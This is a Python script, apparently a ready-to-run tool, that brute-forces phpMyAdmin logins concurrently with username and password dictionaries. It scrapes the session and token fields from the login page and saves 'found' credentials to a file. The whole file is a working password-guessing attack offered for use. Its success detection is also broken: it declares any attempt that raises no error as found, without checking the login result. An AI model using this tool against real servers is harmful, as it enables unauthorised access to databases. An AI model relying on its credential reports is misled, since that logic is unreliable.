#!/usr/bin/env python3
from ast import arg
import sys
import httpx
import html
import re
import os
import argparse
import asyncio
import logging
from datetime import datetime

# Configure logging
logging.basicConfig(
	level=logging.INFO,
	format='%(asctime)s - %(levelname)s - %(message)s',
	datefmt='%Y-%m-%d %H:%M:%S',
	handlers=[
		logging.StreamHandler()
	]
)
logger = logging.getLogger(__name__)

# Suppress httpx logging
logging.getLogger("httpx").setLevel(logging.WARNING)

stop_flag = asyncio.Event()
progress_counter = 0
progress_lock = asyncio.Lock()
total_tasks = 0

async def login(client, url, username, password, semaphore, outfile):
	global progress_counter, total_tasks
	
	# Check if another task already found credentials
	if stop_flag.is_set():
		return
	
	async with semaphore:
		for i in range(3):
			try:
				res = await client.get(url)
				cookies = dict(res.cookies)
				data = {
					'set_session': html.unescape(re.search(r"name=\"set_session\" value=\"(.+?)\"", res.text, re.I).group(1)),
					'token': html.unescape(re.search(r"name=\"token\" value=\"(.+?)\"", res.text, re.I).group(1)),
					'pma_username': username,
					'pma_password': password,
				}
				res = await client.post(url, cookies=cookies, data=data)
				cookies = dict(res.cookies)
				
				logger.info(f"[FOUND] {username} / {password}")
				with open(outfile, "w") as f:
					f.write("%s / %s\n" % (username, password))
				stop_flag.set()
				return
			except Exception as e:
				pass
		
		# Update progress
		async with progress_lock:
			progress_counter += 1
			percentage = (progress_counter / total_tasks) * 100
			print(f"Progress: {percentage:.1f}% ({progress_counter}/{total_tasks})", end='\r')


async def bruteforce(users, passwords, url, max_threads=50, outfile="found.txt"):
	global total_tasks, progress_counter
	
	try:
		logger.info(f"Starting bruteforce attack on {url}")
		logger.info(f"Testing {len(users)} user(s) with {len(passwords)} password(s)")
		logger.info(f"Max concurrent threads: {max_threads}")
		logger.info(f"Output file: {outfile}")
		
		# Calculate estimated time
		total_combinations = len(users) * len(passwords)
		estimated_time_per_request = 1.0  # seconds (average, including retries)
		estimated_total_time = (total_combinations / max_threads) * estimated_time_per_request
		
		hours = int(estimated_total_time // 3600)
		minutes = int((estimated_total_time % 3600) // 60)
		seconds = int(estimated_total_time % 60)
		
		if hours > 0:
			time_str = f"{hours}h {minutes}m {seconds}s"
		elif minutes > 0:
			time_str = f"{minutes}m {seconds}s"
		else:
			time_str = f"{seconds}s"
		
		logger.info(f"Total combinations: {total_combinations}")
		logger.info(f"Estimated time: {time_str}")
		logger.info("-" * 50)
		
		total_tasks = total_combinations
		progress_counter = 0
		
		# Create semaphore to limit concurrent tasks
		semaphore = asyncio.Semaphore(max_threads)
		
		# Use httpx AsyncClient with connection pooling
		limits = httpx.Limits(max_connections=max_threads, max_keepalive_connections=max_threads // 2)
		async with httpx.AsyncClient(timeout=10.0, limits=limits) as client:
			# Process in batches to avoid creating millions of task objects at once
			batch_size = max_threads * 2
			tasks = []
			
			for user in users:
				if stop_flag.is_set():
					break
				for password in passwords:
					if stop_flag.is_set():
						break
					
					task = login(client, url, user, password, semaphore, outfile)
					tasks.append(task)
					
					# Process batch when it reaches batch_size
					if len(tasks) >= batch_size:
						await asyncio.gather(*tasks, return_exceptions=True)
						tasks = []
						if stop_flag.is_set():
							break
				
				if stop_flag.is_set():
					break
			
			# Process remaining tasks
			if tasks and not stop_flag.is_set():
				await asyncio.gather(*tasks, return_exceptions=True)
			
		print()  # New line after progress bar
		logger.info("-" * 50)
		if stop_flag.is_set():
			logger.info("Credentials found! Stopping bruteforce.")
		else:
			logger.warning("Bruteforce completed - no valid credentials found")
	except Exception as e:
		logger.error(f"Error during bruteforce: {str(e)}")
		raise


def main():
	parser = argparse.ArgumentParser(description='e.g. python3 %s -url http://example.com/pma/ -user root -dict password.txt' % (os.path.basename(__file__)))
	parser.add_argument('-url', help='The URL of target website')
	parser.add_argument('-user', default='root', help='The username of MySQL (default: root)')
	parser.add_argument('-udict', default='none.txt', help='The file path of username dictionary (default: NULL)')
	parser.add_argument('-pdict', default='password.txt', help='The file path of password dictionary (default: password.txt)')
	parser.add_argument('-max-threads', type=int, default=50, help='Maximum number of concurrent threads (default: 50)')
	parser.add_argument('-outfile', default='found.txt', help='The file path to save found credentials (default: found.txt)')

	args = parser.parse_args()
	url = args.url
	pwdDictionary = args.pdict
	userDictionary = args.udict
	max_threads = args.max_threads
	outfile = args.outfile

	if url is None:
		parser.print_help()
		return

	#Getting passwords
	try:
		f = open(pwdDictionary, "r")
		passwords = re.split("[\r\n]+", f.read())
		f.close()
		passwords = [p for p in passwords if p]  # Remove empty strings
		logger.info(f"Loaded {len(passwords)} passwords from '{pwdDictionary}'")
	except:
		logger.error(f"Failed to read password file: {pwdDictionary}")
		return

	#Getting users
	try:
		f = open(userDictionary, "r")
		users = re.split("[\r\n]+", f.read())
		f.close()
		users = [u for u in users if u]  # Remove empty strings
		logger.info(f"Loaded {len(users)} users from '{userDictionary}'")
	except:
		users = [args.user]
		logger.info(f"Using default user: {args.user}")
	
	bruteforce_task = bruteforce(users, passwords, url, max_threads, outfile)
	try:
		asyncio.run(bruteforce_task)
	except KeyboardInterrupt:
		logger.warning("Bruteforce cancelled by user")
		sys.exit(0)


if __name__ == '__main__':
	main()
	